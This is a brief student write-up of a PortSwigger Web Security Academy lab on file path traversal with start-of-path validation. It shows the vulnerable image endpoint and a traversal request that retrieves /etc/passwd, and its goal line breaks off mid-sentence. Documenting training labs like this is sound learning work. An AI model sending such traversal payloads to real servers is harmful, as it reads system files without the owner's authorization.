> **Platform:** PortSwigger Web Security Academy  
> **Module:** Path Traversal
> **Lab:** File path traversal, validation of start of path
> **Link:** https://portswigger.net/web-security/file-path-traversal/lab-validate-start-of-path
> **Goal:** Exploit a path traversal vulnerability by validating the start of the
---

## Methodology
1. I identified the vulnerable endpoint. 
```
GET /image?filename=/var/www/images/21.jpg HTTP/2
```
I see the full file path, so I keep it in my testing payloads.

![normal payload](images/1.png)

2. I tried the following payload and it got me the file
```
GET /image?filename=/var/www/images/../../../etc/passwd HTTP/2
```
![Success Case](images/2.png)
